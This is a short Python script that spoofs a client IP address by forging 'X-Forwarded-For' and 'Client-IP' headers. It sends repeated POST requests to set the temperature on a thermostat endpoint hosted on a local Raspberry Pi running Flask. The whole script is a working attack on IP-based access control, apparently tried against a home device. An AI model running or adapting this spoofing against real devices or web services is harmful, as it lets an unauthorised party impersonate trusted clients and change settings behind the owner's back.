import requests
import time

target_url = "http://raspberrypi.local/thermostat/set"
fake_ip = "192.168.1.50"

# We "inject" the fake IP into the headers that Flask looks at
headers = {
    'X-Forwarded-For': fake_ip,
    'Client-IP': fake_ip
}

print(f"🕵️ Sending Spoofed Requests as {fake_ip}...")

for i in range(10):
    try:
        # Sending a standard POST request with the fake identity
        response = requests.post(target_url, data={'temp': '22'}, headers=headers, timeout=5)
        print(f"Sent spoofed request {i+1} | Status: {response.status_code}")
    except Exception as e:
        print(f"Error: {e}")
    time.sleep(1)